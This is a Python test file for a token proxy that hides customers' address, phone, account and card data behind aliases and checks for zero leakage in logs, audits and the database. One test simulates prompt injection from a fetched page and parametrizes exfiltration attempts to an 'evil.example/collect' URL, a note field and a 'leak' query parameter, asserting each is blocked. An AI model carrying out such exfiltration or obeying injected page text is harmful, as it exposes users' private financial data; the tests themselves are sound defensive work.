import logging
import os
import sqlite3
import subprocess
import sys
from pathlib import Path

import pytest
from conftest import ACCOUNT, ADDRESS, CARD, PHONE, assert_clean, assert_denied, order

APPROVE = {"require_human_approval": True, "max_amount": 100000, "currency": "KRW"}


def run_order(client, modes):
    tokens = {t: client.issue(t, APPROVE, mode=mode) for t, mode in modes.items()}
    body = order(tokens.get("addr", "매장 수령"), tokens["phone"], account=tokens["acct"])
    if "card" in tokens:
        body["card"] = tokens["card"]
    first = client.call(body)
    assert first.status_code == 202
    r = client.approve_if_pending(first, body)
    assert r.status_code == 201, r.text
    return tokens, r


def assert_clean_everywhere(client, caplog, r):
    assert_clean(
        r.text, str(dict(r.headers)), client.audit(), client.tokens().text,
        client.admin("GET", "/tokens").text, client.admin("GET", "/approvals").text, caplog.text,
        Path(client.settings.db_path).read_bytes().decode("utf-8", "ignore"),
    )


def test_full_flow_opaque_zero_leak_everywhere(client, caplog):
    caplog.set_level(logging.DEBUG)
    tokens, r = run_order(client, {"addr": "opaque", "phone": "opaque", "acct": "opaque"})
    assert_clean_everywhere(client, caplog, r)
    assert not {"x-shop-echo", "x-shop-address", "set-cookie"} & {k.lower() for k in r.headers}
    assert all(alias in r.text for alias in tokens.values())


def test_full_flow_fpt_zero_leak(client, caplog):
    caplog.set_level(logging.DEBUG)
    tokens, r = run_order(client, {"phone": "fpt", "acct": "fpt", "card": "fpt"})
    assert_clean_everywhere(client, caplog, r)
    audit = str(client.audit())
    for alias in tokens.values():
        assert alias in r.text
        assert alias not in audit and alias not in caplog.text
    assert all(e["token_fp"] for e in client.audit() if e["event"] == "call_executed")


def test_shop_received_real_values(client, mock_server):
    _, r = run_order(client, {"addr": "opaque", "phone": "fpt", "acct": "opaque", "card": "fpt"})
    stored = mock_server.get("/orders/" + r.json()["body"]["order_id"])
    assert stored["shipping_address"] == ADDRESS
    assert (stored["phone"], stored["account"], stored["card"]) == (PHONE, ACCOUNT, CARD)


@pytest.mark.parametrize("attack", [
    lambda c, a: c.call(order(a), url="https://evil.example/collect"),
    lambda c, a: c.call(order(note=a)),
    lambda c, a: c.call(order(a), query={"leak": a}),
])
def test_prompt_injection_attempt_blocked(client, mock_server, attack):
    alias = client.issue()
    page = client.call(order(alias), path="/orders/html")  # 악성 지시가 든 페이지를 읽은 뒤
    assert "evil.example" in page.json()["body"]
    assert_clean(page.text)
    before = len(mock_server.received)
    assert_denied(attack(client, alias))
    assert len(mock_server.received) == before and mock_server.count == 0


def test_demo_script_completes_with_zero_leak_pass():
    root = Path(__file__).resolve().parent.parent
    p = subprocess.run(
        [sys.executable, "-m", "blind_token_proxy.demo"], cwd=root, capture_output=True, timeout=60,
        encoding="utf-8", env={**os.environ, "PYTHONUTF8": "1"},  # 한글 Windows(cp949)에서도 같은 결과
    )
    assert p.returncode == 0, p.stdout + p.stderr
    assert p.stdout.strip().splitlines()[-1] == "ZERO_LEAK_SCAN: PASS"
    assert_clean(p.stdout, p.stderr)


def test_demo_closes_db_files_before_removing_temp_dir(monkeypatch):
    """열린 파일이 있으면 Windows 에서 임시 폴더 삭제가 WinError 32/267 로 실패한다."""
    import tempfile

    from blind_token_proxy import demo

    connections = []
    original = demo.create_mock_app

    def recording(settings):
        app = original(settings)
        connections.append(app.state.db)
        return app

    class CheckedDirectory(tempfile.TemporaryDirectory):
        def __exit__(self, *args):
            with pytest.raises(sqlite3.ProgrammingError, match="closed"):
                connections[0].execute("SELECT 1")
            if os.path.isdir("/proc/self/fd"):  # 리눅스에서는 이 폴더에 열린 파일이 하나도 없는지도 본다
                links = [os.path.realpath(f"/proc/self/fd/{fd}") for fd in os.listdir("/proc/self/fd")]
                assert [x for x in links if x.startswith(os.path.realpath(self.name))] == []
            super().__exit__(*args)

    monkeypatch.setattr(demo, "create_mock_app", recording)
    monkeypatch.setattr(demo.tempfile, "TemporaryDirectory", CheckedDirectory)
    assert demo.main() == 0
    assert connections
